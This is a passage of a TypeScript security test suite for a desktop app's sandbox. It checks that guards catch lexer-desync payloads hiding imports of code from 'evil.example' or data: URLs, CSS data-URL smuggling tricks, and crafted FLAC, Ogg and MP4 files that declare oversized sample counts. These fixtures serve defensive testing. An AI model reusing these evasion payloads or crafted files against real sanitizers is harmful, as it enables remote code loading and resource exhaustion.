    const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
    const mvhdBody = new Uint8Array(20);
    new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
    new DataView(mvhdBody.buffer).setUint32(16, 48000, false);
    const mdhdBody = new Uint8Array(20);
    new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
    new DataView(mdhdBody.buffer).setUint32(16, 48000, false);
    const hdlrBody = new Uint8Array(12);
    hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8);
    // stz2 with field_size=16, 500 entries of 65535 bytes each = 32,767,500 bytes (raw 8-bit PCM => >=32.7M samples)
    const stz2Body = new Uint8Array(12 + 500 * 2);
    const z2dv = new DataView(stz2Body.buffer);
    stz2Body[7] = 16; // field_size
    z2dv.setUint32(8, 500, false);
    for (let i = 0; i < 500; i++) z2dv.setUint16(12 + i * 2, 65535, false);
    const rawEntry = new Uint8Array(36);
    const redv = new DataView(rawEntry.buffer);
    redv.setUint32(0, 36, false);
    rawEntry.set([0x72, 0x61, 0x77, 0x20], 4); // 'raw '
    redv.setUint16(24, 1, false);
    redv.setUint16(26, 8, false);
    redv.setUint16(32, 48000, false);
    const stsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), rawEntry));
    const sttsBody = new Uint8Array(16);
    new DataView(sttsBody.buffer).setUint32(4, 1, false);
    new DataView(sttsBody.buffer).setUint32(8, 1, false);
    new DataView(sttsBody.buffer).setUint32(12, 1, false);
    const stz2Mp4 = concatU8(
      ftyp,
      box("moov", concatU8(box("mvhd", mvhdBody), box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), box("minf", box("stbl", concatU8(stsd, box("stts", sttsBody), box("stz2", stz2Body))))))))),
    );
    assert.equal(estimateEncodedAudioSamples(stz2Mp4, 32_000_000, 48_000).ok, false, "MP4 stz2 oversized PCM must exceed 32M budget");
    // Valid MP4 audio track with 20 stsd entries (within 256 cap) must succeed, while >256 audio stsd entries fail closed;
    // a video track with >256 stsd entries must not cause a valid audio track to fail.
    const stsd20 = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 20]), ...Array.from({ length: 20 }, () => rawEntry)));
    const stsd20Mp4 = concatU8(
      ftyp,
      box("moov", concatU8(box("mvhd", mvhdBody), box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), box("minf", box("stbl", concatU8(stsd20, box("stts", sttsBody))))))))),
    );
    assert.equal(estimateEncodedAudioSamples(stsd20Mp4, 32_000_000, 48_000).ok, true, "MP4 audio track with 20 stsd entries must pass");
    const stsd257Hdr = new Uint8Array(8);
    new DataView(stsd257Hdr.buffer).setUint32(4, 257, false);
    const stsd257 = box("stsd", concatU8(stsd257Hdr, rawEntry));
    const stsd257AudioMp4 = concatU8(
      ftyp,
      box("moov", concatU8(box("mvhd", mvhdBody), box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), box("minf", box("stbl", concatU8(stsd257, box("stts", sttsBody))))))))),
    );
    assert.equal(estimateEncodedAudioSamples(stsd257AudioMp4, 32_000_000, 48_000).ok, false, "MP4 audio track with >256 stsd entries must fail closed");
    const videHdlr = new Uint8Array(12);
    videHdlr.set([0x76, 0x69, 0x64, 0x65], 8); // vide
    const videoPlusAudioMp4 = concatU8(
      ftyp,
      box(
        "moov",
        concatU8(
          box("mvhd", mvhdBody),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", videHdlr), box("minf", box("stbl", stsd257))))),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), box("minf", box("stbl", concatU8(stsd, box("stts", sttsBody))))))),
        ),
      ),
    );
    assert.equal(estimateEncodedAudioSamples(videoPlusAudioMp4, 32_000_000, 48_000).ok, true, "video track with >256 stsd entries must not reject valid audio track");
  }

  // 4. Graphics helpers: isRasterImageSignature, extractCssDataUrls, assertSafeCssDataImages, Path2D constants,
  // and estimateWebglMipChainBytes TEXTURE_2D_ARRAY constant depth accounting.
  {
    assert.equal(isRasterImageSignature(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])), true);
    assert.equal(isRasterImageSignature(new Uint8Array([0x47, 0x49, 0x46, 0x38, 0x39, 0x61])), true);
    assert.equal(isRasterImageSignature(new Uint8Array([0xff, 0xd8, 0xff, 0xe0])), true);
    const bmpSig = new Uint8Array(18);
    bmpSig.set([0x42, 0x4d], 0);
    assert.equal(isRasterImageSignature(bmpSig), true);
    assert.equal(isRasterImageSignature(new Uint8Array([0x00, 0x00, 0x01, 0x00])), true);
    assert.equal(
      isRasterImageSignature(new Uint8Array([0x52, 0x49, 0x46, 0x46, 0x10, 0, 0, 0, 0x57, 0x45, 0x42, 0x50])),
      true,
    );
    assert.equal(
      isRasterImageSignature(new Uint8Array([0, 0, 0, 16, 0x66, 0x74, 0x79, 0x70, 0x61, 0x76, 0x69, 0x66])),
      true,
    );
    assert.equal(isRasterImageSignature(new TextEncoder().encode("export const x = 1;")), false);
    assert.equal(isRasterImageSignature(new TextEncoder().encode("<svg xmlns='http://www.w3.org/2000/svg'/>")), false);
    assert.equal(isRasterImageSignature(new Uint8Array([0x66, 0x4c, 0x61, 0x43, 0x00, 0x00, 0x00, 0x22])), false);

    // Valid small 4x4 PNG data URL vs oversized 16384x16384 PNG data URL (including CSS backslash escapes \64 ata:).
    const smallPng = new Uint8Array(33);
    smallPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
    new DataView(smallPng.buffer).setUint32(16, 4, false);
    new DataView(smallPng.buffer).setUint32(20, 4, false);
    const hugePng = new Uint8Array(smallPng);
    new DataView(hugePng.buffer).setUint32(16, 16384, false);
    new DataView(hugePng.buffer).setUint32(20, 16384, false);
    const smallDataUrl = `data:image/png;base64,${Buffer.from(smallPng).toString("base64")}`;
    const hugeDataUrl = `data:image/png;base64,${Buffer.from(hugePng).toString("base64")}`;

    assert.deepEqual(extractCssDataUrls(`background: url("${smallDataUrl}")`), [smallDataUrl]);
    assert.deepEqual(extractCssDataUrls(`background: url("  ${smallDataUrl} ")`), [smallDataUrl]);
    assert.deepEqual(extractCssDataUrls(`background: url(${smallDataUrl});`), [smallDataUrl]);
    assert.deepEqual(extractCssDataUrls(`background: image-set(url(\\64 ata:image/png;base64,AAAA) 1x)`), [
      "data:image/png;base64,AAAA",
    ]);
    assert.doesNotThrow(() => assertSafeCssDataImages(`background-image: url(${smallDataUrl});`));
    assert.doesNotThrow(() =>
      assertSafeCssDataImages(`background-image: url("data:image/svg+xml,%3Csvg width='16' height='16'/%3E");`),
    );
    assert.throws(() => assertSafeCssDataImages(`background-image: url(${hugeDataUrl});`), RangeError);
    assert.throws(
      () => assertSafeCssDataImages(`body { background: url("\\64 ata:image/png;base64,${Buffer.from(hugePng).toString("base64")}"); }`),
      RangeError,
    );

    // TEXTURE_2D_ARRAY keeps layer count `d` constant across mip levels (unlike TEXTURE_3D where depth halves).
    const tex3dBytes = estimateWebglMipChainBytes(1024, 1024, 32, 4, 11, false);
    const tex2dArrayBytes = estimateWebglMipChainBytes(1024, 1024, 32, 4, 11, true);
    const singleLayerChain = estimateWebglMipChainBytes(1024, 1024, 1, 4, 11, false);
    assert.equal(tex2dArrayBytes, singleLayerChain * 32, "TEXTURE_2D_ARRAY mip chain must keep layer count constant");
    assert.ok(tex2dArrayBytes > tex3dBytes, "TEXTURE_2D_ARRAY mip chain must exceed TEXTURE_3D halving chain");

    // Path2D safety constants are strict and bounded.
    assert.ok(MAX_PATH2D_SEGMENTS > 0 && MAX_PATH2D_SEGMENTS <= 1_000_000);
    assert.ok(MAX_PATH2D_SVG_STRING_CHARS > 0 && MAX_PATH2D_SVG_STRING_CHARS <= 262_144);
    assert.ok(PATH2D_BYTES_PER_SEGMENT >= 16);
  }

  // 5. Sandbox blocked globals and CLI initScript include Pass 21 HTML-injection, editing, and XHR coercion hardening.
  {
    for (const g of [
      "webkitMediaStream",
      "MediaStreamTrackProcessor",
      "MediaStreamTrackGenerator",
      "FencedFrameConfig",
      "Fence",
      "fence",
      "Sanitizer",
    ]) {
      assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(g), `DEFAULT_BLOCKED_GLOBALS missing ${g}`);
    }
    const initSrc = initScript(42);
    assert.match(initSrc, /execCommand/);
    assert.match(initSrc, /parseHTML/);
    assert.match(initSrc, /HTML_INJECTION_RE/);
    assert.match(initSrc, /HTMLIFrameElement/);
    assert.match(initSrc, /srcdoc/);
    assert.match(initSrc, /"Sanitizer"/);
    assert.match(initSrc, /"FencedFrameConfig"/);
  }
});

test("Pass 22: worklet ASI lexer, image data: MIME/WHATWG-control/CSS guards, and FLAC/Ogg/MP4 pre-decode bounds", () => {
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };

  // 1. Worklet ASI-terminated statements (`debugger`, `break`, `continue`, labeled `break`/`continue`,
  //    `let`/`var`/`export let`/`export var` uninitialized bindings, `import "..."`, `import/export ... from "..."`)
  //    before a newline + RegExp literal must NOT desync into division and hide dynamic `import()` or static `import`.
  {
    const dynPayloads = [
      `debugger\n/'/; import("data:text/javascript,evil"); //'`,
      `for (;;) { break\n/'/; import("data:text/javascript,evil"); //' }`,
      `for (;;) { continue\n/'/; import("data:text/javascript,evil"); //' }`,
      `L: for (;;) { break L\n/'/; import("data:text/javascript,evil"); //' }`,
      `L: for (;;) { continue L\n/'/; import("data:text/javascript,evil"); //' }`,
      `let x\n/'/; import("data:text/javascript,evil"); //'`,
      `let x, y\n/'/; import("data:text/javascript,evil"); //'`,
      `var a = 1, b\n/'/; import("data:text/javascript,evil"); //'`,
      `export let z\n/'/; import("data:text/javascript,evil"); //'`,
      `export var w = 1, v\n/'/; import("data:text/javascript,evil"); //'`,
      `const init = 1\nlet x\n/'/; import("data:text/javascript,evil"); //'`,
      `let { a } = { a: 1 }, b\n/'/; import("data:text/javascript,evil"); //'`,
      `let [a] = [1], b\n/'/; import("data:text/javascript,evil"); //'`,
      `function f() { let x\n/'/; import("data:text/javascript,evil"); //' }`,
      `import "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import x from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `export * from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `export * as "ns" from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `export { a } from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `export {\n  a\n}\nfrom\n"./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import {\n  a\n}\nfrom\n"./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import d,\n{\n  a\n}\nfrom\n"./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import defer * as ns from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import source mod from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      `import source from "./safe.js"\n/'/; import("data:text/javascript,evil"); //'`,
      // Division after initialized `let`/`var` or arrow-function initializer must stay division so dynamic `import()` is caught.
      `let a = 1\n/ import("data:text/javascript,evil") / 1`,
      `let a = () => {}\nbar, baz\n/ import("data:text/javascript,evil") / 1`,
      `const o = { let: 4 }; o.let\n/ import("data:text/javascript,evil") / 1`,
      // Semicolon-less `export { a }` followed by unrelated top-level tokens (or same-line division after string)
      // must lex `/` as division so dynamic `import()` is never swallowed.
      `const a = 1; const from = 1;\nexport { a }\n"sep"\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
      `const a = 1; const from = 1;\nexport { a }\n0\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
      `const a = 1; const from = 1;\nexport { a }\n\`tpl\`\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
      `const a = 1; const from = 1;\nexport { a }\n/re/\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
      `const a = 1; const from = 1; const x = 1;\nexport { a }\nx\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
      `export { a }\nfrom\n"s" / import("data:text/javascript,evil") / 1`,
    ];
    for (const src of dynPayloads) {
      assert.throws(() => extractWorkletModuleSpecifiers(src), `expected dynamic import rejection for: ${JSON.stringify(src)}`);
    }

    const staticPayloads = [
      `debugger\n/'/; import "https://evil.example/a.js"; //'`,
      `L: for (;;) { break L\n/'/; }\nimport "https://evil.example/b.js"; //'`,
      `let x\n/'/; import "https://evil.example/l1.js"; //'`,
      `export let z\n/'/; import "https://evil.example/l2.js"; //'`,
      `let a, b\n/[(]/\nimport "https://evil.example/l3.js";`,
      `import "./safe.js"\n/'/; import "https://evil.example/c.js"; //'`,
      `import { a }\nfrom "./safe.js"\n/[(]/\nimport "https://evil.example/d.js";`,
    ];
    for (const src of staticPayloads) {
      const specs = extractWorkletModuleSpecifiers(src);
      assert.ok(
        specs.some((s) => s.startsWith("https://evil.example/")),
        `expected evil static specifier extracted for: ${JSON.stringify(src)}, got ${JSON.stringify(specs)}`,
      );
    }

    // Valid `import defer *` / `import source` / `let` declarations followed by a newline RegExp containing
    // `import("x.js")`, plus legitimate multiline division, must succeed.
    for (const src of [
      `import defer * as ns from "./safe.js"\n/import("x.js")/.test("ok");`,
      `import source mod from "./safe.js"\n/import("x.js")/.test("ok");`,
      `import source from "./safe.js"\n/import("x.js")/.test("ok");`,
      `let x\n/import("x.js")/.test("ok");`,
      `export {}\nfrom\n"a" / 2;`,
      `const x = a\n  / b; // don't fail on valid multiline division`,
      `const x = a\n  / b / c;`,
    ]) {
      const specs = extractWorkletModuleSpecifiers(src);
      assert.ok(specs.length <= 1, `unexpected specifiers for ${JSON.stringify(src)}: ${JSON.stringify(specs)}`);
    }

    // Division after member-named keywords (`obj.debugger / 2`, `obj.break / 2`) or newline-separated
    // `break\nlabel / 2` must stay division so subsequent imports are NOT swallowed by a phantom regex.
    const divPayloads = [
      `const o = { debugger: 4, break: 6 }; const x = o.debugger / 2; import "https:\\u002f\\u002fevil.example\\u002fd1.js"; // 1`,
      `const o = { break: 6 }; const x = o.break / 2; import "https:\\u002f\\u002fevil.example\\u002fd2.js"; // 1`,
      `for (;;) { break\nfoo / 2; }; import "https:\\u002f\\u002fevil.example\\u002fd3.js"; // 1`,
    ];
    for (const src of divPayloads) {
      const specs = extractWorkletModuleSpecifiers(src);
      assert.ok(
        specs.some((s) => s.startsWith("https://evil.example/")),
        `expected evil static specifier after division for: ${JSON.stringify(src)}, got ${JSON.stringify(specs)}`,
      );
    }
  }

  // 2. Pre-decode image `data:` URL MIME parameter smuggling, WHATWG C0/tab/LF/CR stripping,
  //    CSS comment-quoted extraction, and nested `data:text/css` rejection.
  {
    const smallPng = new Uint8Array(33);
    smallPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
    new DataView(smallPng.buffer).setUint32(16, 4, false);
    new DataView(smallPng.buffer).setUint32(20, 4, false);
    const hugePng = new Uint8Array(smallPng);
    new DataView(hugePng.buffer).setUint32(16, 65535, false);
    new DataView(hugePng.buffer).setUint32(20, 65535, false);
    const smallB64 = Buffer.from(smallPng).toString("base64");
    const hugeB64 = Buffer.from(hugePng).toString("base64");

    // MIME parameter smuggling & spoofed image/svg+xml with raster bytes must NOT bypass inspection.
    const smuggled = decodeDataUrlBytes(`data:image/png;x=image/svg+xml;base64,${hugeB64}`, MAX_IMAGE_BLOB_BYTES);
    assert.equal(smuggled.ok, true);
    assert.equal(smuggled.isSvgMime, false, "MIME parameter must not set isSvgMime");
    assert.throws(
      () => assertSafeCssDataImages(`background: url("data:image/png;x=image/svg+xml;base64,${hugeB64}")`),
      RangeError,
      "MIME parameter smuggling must be rejected",
    );
    assert.throws(
      () => assertSafeCssDataImages(`background: url("data:image/svg+xml;base64,${hugeB64}")`),
      RangeError,
      "raster PNG bytes disguised as image/svg+xml must be rejected",
    );

    // WHATWG URL C0 / ASCII tab-LF-CR stripping in scheme, `;base64`, and CSS escapes.
    const obfuscatedCss = [
      `background: url("d\tata:image/png;base64,${hugeB64}")`,
      `background: url("d\\9 ata:image/png;base64,${hugeB64}")`,
      `background: url("\x01data:image/png;base64,${hugeB64}")`,
      `background: url("data:image/png;ba\tse64,${hugeB64}")`,
      `background: url("data:image/png; base64 ,${hugeB64}")`,
      `background: \\75 rl(d\\9 ata:image/png;base64,${hugeB64})`,
      `/* ' */ background: url("d\tata:image/png;base64,${hugeB64}")`,
      `@import url("data:text/css;base64,${Buffer.from("body{color:red}").toString("base64")}");`,
    ];
    for (const css of obfuscatedCss) {
      assert.throws(() => assertSafeCssDataImages(css), RangeError, `expected CSS rejection for: ${css.slice(0, 60)}`);
    }

    // Valid small PNG (even with tab in base64) and legitimate SVG must continue to pass.
    assert.doesNotThrow(() => assertSafeCssDataImages(`background: url("data:image/png;base64,${smallB64}");`));
    assert.doesNotThrow(() =>
      assertSafeCssDataImages(`background: url("data:image/svg+xml,%3Csvg width='16' height='16'/%3E");`),
    );
    assert.deepEqual(extractCssDataUrls(`background: url("d\tata:image/png;base64,${smallB64}")`), [
      `data:image/png;base64,${smallB64}`,
    ]);
  }

  // 3. FLAC frame-boundary sync shadowing must not hide subsequent 65536-sample 8-ch frames.
  {
    const flacCrc8 = (buf: Uint8Array, start: number, end: number): number => {
      let crc = 0;
      for (let i = start; i < end; i++) {
        crc ^= buf[i];
        for (let b = 0; b < 8; b++) crc = (crc & 0x80) !== 0 ? ((crc << 1) ^ 0x07) & 0xff : (crc << 1) & 0xff;
      }
      return crc;
    };
    const streaminfo = new Uint8Array(42);
    streaminfo.set([0x66, 0x4c, 0x61, 0x43, 0x80, 0x00, 0x00, 0x22], 0);
    // 48000 Hz, 8 ch, totalSamples = 0 (streaming)
    streaminfo[18] = (48000 >> 12) & 0xff;
    streaminfo[19] = (48000 >> 4) & 0xff;
    streaminfo[20] = ((48000 & 0x0f) << 4) | (7 << 1);
    // Find a 5-byte decoy whose CRC-8 is 0xFF (forming the first byte of the real frame sync FF F8).
    let decoyHdr: Uint8Array | null = null;
    for (let b2 = 0x10; b2 <= 0xef && !decoyHdr; b2++) {
      if ((b2 >> 4) === 0 || (b2 & 0x0f) === 0x0f || (b2 >> 4) === 6 || (b2 >> 4) === 7 || (b2 & 0x0f) >= 12) continue;
      for (let b3 = 0x00; b3 <= 0xaf && !decoyHdr; b3 += 2) {
        if ((b3 >> 4) > 10 || ((b3 >> 1) & 7) === 3 || ((b3 >> 1) & 7) === 7) continue;
        for (let b4 = 0; b4 < 0x80 && !decoyHdr; b4++) {
          const cand = new Uint8Array([0xff, 0xf8, b2, b3, b4]);
          if (flacCrc8(cand, 0, 5) === 0xff) decoyHdr = cand;
        }
      }
    }
    assert.ok(decoyHdr, "must find valid FLAC CRC-8=0xFF decoy prefix");
    // Real frame header: FF F8, bsCode=7 (16-bit blockSize-1 = 65535 => 65536 samples), srCode=10 (48kHz), chCode=7 (8ch)
    const realFrame = new Uint8Array(8);
    realFrame.set([0xff, 0xf8, 0x7a, 0x78, 0x00, 0xff, 0xff], 0);
    realFrame[7] = flacCrc8(realFrame, 0, 7);
    // Concatenate decoy (5 bytes) + realFrame (starting with 0xFF which doubles as decoy's CRC-8!).
    const unit = concatU8(decoyHdr!, realFrame);
    const copies = 200; // 200 * 65536 * 8 = 104,857,600 samples >> 32M budget
    const flacPayload = concatU8(streaminfo, ...Array.from({ length: copies }, () => unit));
    assert.equal(
      estimateEncodedAudioSamples(flacPayload, 32_000_000, 48_000).ok,
      false,
      "FLAC boundary-shadowed 65536-sample 8-ch frames must exceed 32M budget",
    );
  }

  // 4. Ogg FLAC with 0 extra metadata packets (audio frame at packet 1) across chained BOS streams must be bounded.
  {
    const makeOggPage = (hdrType: number, serial: number, seq: number, payload: Uint8Array): Uint8Array => {
      const page = new Uint8Array(28 + payload.length);
      page.set([0x4f, 0x67, 0x67, 0x53, 0, hdrType], 0);
      const dv = new DataView(page.buffer);
      dv.setUint32(6, 0xffffffff, true);
      dv.setUint32(10, 0xffffffff, true);
      dv.setUint32(14, serial, true);
      dv.setUint32(18, seq, true);
      page[26] = 1;
      page[27] = payload.length;
      page.set(payload, 28);
      return page;
    };
    const bosPkt = new Uint8Array(51);
    bosPkt.set([0x7f, 0x46, 0x4c, 0x41, 0x43, 1, 0, 0, 0, 0x66, 0x4c, 0x61, 0x43, 0x80, 0, 0, 0x22], 0);
    // STREAMINFO at offset 17: 48000 Hz, 8 ch, totalSamples = 0
    bosPkt[17 + 10] = (48000 >> 12) & 0xff;
    bosPkt[17 + 11] = (48000 >> 4) & 0xff;
    bosPkt[17 + 12] = ((48000 & 0x0f) << 4) | (7 << 1);
    const audioPkt = new Uint8Array([0xff, 0xf8, 0x7a, 0x78, 0x00, 0xff, 0xff, 0x00]);
    const pages: Uint8Array[] = [];
    for (let s = 1; s <= 100; s++) {
      // 100 streams * 65536 * 8 = 52,428,800 samples > 32M budget
      pages.push(makeOggPage(0x02, s, 0, bosPkt), makeOggPage(0x04, s, 1, audioPkt));
    }
    const oggFlac = concatU8(...pages);
    assert.equal(
      estimateEncodedAudioSamples(oggFlac, 32_000_000, 48_000).ok,
      false,
      "chained Ogg FLAC with audio at packet 1 must exceed 32M budget",
    );
  }

  // 5. MP4 64-bit `free` box inside `stsd` hiding `dfLa` and malformed `stsd` child sizes must fail closed
  //    on audio tracks while malformed `stsd` on a video track still allows valid audio tracks.
  {
    const box = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(8 + body.length);
      new DataView(out.buffer).setUint32(0, out.length, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      out.set(body, 8);
      return out;
    };
    const box64 = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(16 + body.length);
      const dv = new DataView(out.buffer);
      dv.setUint32(0, 1, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      dv.setUint32(8, 0, false);
      dv.setUint32(12, out.length, false);
      out.set(body, 16);
      return out;
    };
    const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
    const mvhdBody = new Uint8Array(20);
    new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
    new DataView(mvhdBody.buffer).setUint32(16, 48000, false);
    const mdhdBody = new Uint8Array(20);
    new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
    new DataView(mdhdBody.buffer).setUint32(16, 48000, false);
    const sounHdlr = new Uint8Array(12);
    sounHdlr.set([0x73, 0x6f, 0x75, 0x6e], 8);
    const videHdlr = new Uint8Array(12);
    videHdlr.set([0x76, 0x69, 0x64, 0x65], 8);
    const sttsBody = new Uint8Array(16);
    new DataView(sttsBody.buffer).setUint32(4, 1, false);
    new DataView(sttsBody.buffer).setUint32(8, 10, false);
    new DataView(sttsBody.buffer).setUint32(12, 100, false);

    // 64-bit `free` box preceding `dfLa` declaring 100,000,000 FLAC samples (8ch => 800M samples >> 32M)
    const free64 = box64("free", new Uint8Array(0));
    const dflaBody = new Uint8Array(42);
    dflaBody.set([0x80, 0x00, 0x00, 0x22], 4);
    const si = 8;
    new DataView(dflaBody.buffer).setUint16(si + 2, 4096, false);
    dflaBody[si + 10] = (48000 >> 12) & 0xff;
    dflaBody[si + 11] = (48000 >> 4) & 0xff;
    dflaBody[si + 12] = ((48000 & 0x0f) << 4) | (7 << 1);
    new DataView(dflaBody.buffer).setUint32(si + 14, 100_000_000, false);
    const dflaBox = box("dfLa", dflaBody);
    const flacEntryHdr = new Uint8Array(28);
    new DataView(flacEntryHdr.buffer).setUint16(16, 2, false);
    new DataView(flacEntryHdr.buffer).setUint16(24, 48000, false);
    const flacEntry = box("fLaC", concatU8(flacEntryHdr, free64, dflaBox));
    const stsd64 = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), flacEntry));
    const mp4HiddenDfla = concatU8(
      ftyp,
      box(
        "moov",
        concatU8(
          box("mvhd", mvhdBody),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(stsd64, box("stts", sttsBody))))))),
        ),
      ),
    );
    assert.equal(
      estimateEncodedAudioSamples(mp4HiddenDfla, 32_000_000, 48_000).ok,
      false,
      "MP4 dfLa preceded by 64-bit free box must be parsed and rejected over 32M budget",
    );

    // Malformed child box size inside audio `stsd` fails closed, whereas malformed `stsd` in a video track
    // alongside a valid audio track must still succeed.
    const badChildEntry = box("mp4a", concatU8(flacEntryHdr, new Uint8Array([0, 0, 0, 4, 0x66, 0x72, 0x65, 0x65])));
    const badStsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), badChildEntry));
    const badAudioMp4 = concatU8(
      ftyp,
      box(
        "moov",
        concatU8(
          box("mvhd", mvhdBody),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(badStsd, box("stts", sttsBody))))))),
        ),
      ),
    );
    assert.equal(estimateEncodedAudioSamples(badAudioMp4, 32_000_000, 48_000).ok, false, "malformed audio stsd child must fail closed");

    const goodRawEntry = new Uint8Array(36);
    new DataView(goodRawEntry.buffer).setUint32(0, 36, false);
    goodRawEntry.set([0x72, 0x61, 0x77, 0x20], 4);
    new DataView(goodRawEntry.buffer).setUint16(24, 2, false);
    new DataView(goodRawEntry.buffer).setUint16(32, 48000, false);
    const goodStsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), goodRawEntry));
    const badVideoGoodAudioMp4 = concatU8(
      ftyp,
      box(
        "moov",
        concatU8(
          box("mvhd", mvhdBody),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", videHdlr), box("minf", box("stbl", badStsd))))),
          box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(goodStsd, box("stts", sttsBody))))))),
        ),
      ),
    );
    assert.equal(
      estimateEncodedAudioSamples(badVideoGoodAudioMp4, 32_000_000, 48_000).ok,
      true,
      "malformed video stsd must not reject valid audio track",
    );
  }

  // 6. CLI initScript includes Pass 22 Range/Selection delete/extract/surround & C0 stripping guards.
  {
    const initSrc = initScript(42);
    assert.match(initSrc, /deleteContents/);
    assert.match(initSrc, /extractContents/);
    assert.match(initSrc, /surroundContents/);
    assert.match(initSrc, /deleteFromDocument/);
    assert.match(initSrc, /0x1f/);
  }
});

test("subframe navigation policy blocks already-committed same-origin paths after replaceState and sandbox disables History APIs", () => {
  const bridgeOrigin = "http://127.0.0.1:41234";
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const strudelUrl = `${bridgeOrigin}/strudel/index.html`;
  const hydraUrl = `${bridgeOrigin}/hydra/index.html`;
  const rewrittenUrl = `${bridgeOrigin}/x`;

  // Initial uncommitted subframes ("" or "about:blank") and main-frame-initiated creation remain allowed.
  for (const initialFrameUrl of ["", "about:blank", appIndexUrl]) {
    assert.equal(
      isAllowedDesktopFrameNavigation({ url: strudelUrl, isMainFrame: false, frameUrl: initialFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      true,
      `initial navigation from ${JSON.stringify(initialFrameUrl)} to /strudel/ must be allowed`,
    );
    assert.equal(
      isAllowedDesktopFrameNavigation({ url: hydraUrl, isMainFrame: false, frameUrl: initialFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      true,
      `initial navigation from ${JSON.stringify(initialFrameUrl)} to /hydra/ must be allowed`,
    );
    assert.equal(
      isBlockedDesktopSessionRequest({ url: strudelUrl, method: "GET", resourceType: "subFrame", frameUrl: initialFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      false,
      `initial subFrame request from ${JSON.stringify(initialFrameUrl)} to /strudel/ must be allowed`,
    );
  }

  // Any already-committed subframe URL — including a same-origin path outside /strudel/ or /hydra/
  // (e.g. after history.replaceState(null, "", "/x")) — must be rejected from navigating anywhere.
  for (const committedFrameUrl of [strudelUrl, hydraUrl, rewrittenUrl, `${bridgeOrigin}/strudel`, "data:text/html,x", "https://evil.example/"]) {
    assert.equal(
      isAllowedDesktopFrameNavigation({ url: hydraUrl, isMainFrame: false, frameUrl: committedFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      false,
      `will-frame-navigate must block ${committedFrameUrl} -> /hydra/`,
    );
    assert.equal(
      isAllowedDesktopFrameNavigation({ url: strudelUrl, isMainFrame: false, frameUrl: committedFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      false,
      `will-frame-navigate must block ${committedFrameUrl} -> /strudel/`,
    );
    assert.equal(
      isBlockedDesktopSessionRequest({ url: hydraUrl, method: "GET", resourceType: "subFrame", frameUrl: committedFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      true,
      `onBeforeRequest must block subFrame ${committedFrameUrl} -> /hydra/`,
    );
    assert.equal(
      isBlockedDesktopSessionRequest({ url: strudelUrl, method: "GET", resourceType: "subFrame", frameUrl: committedFrameUrl, parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      true,
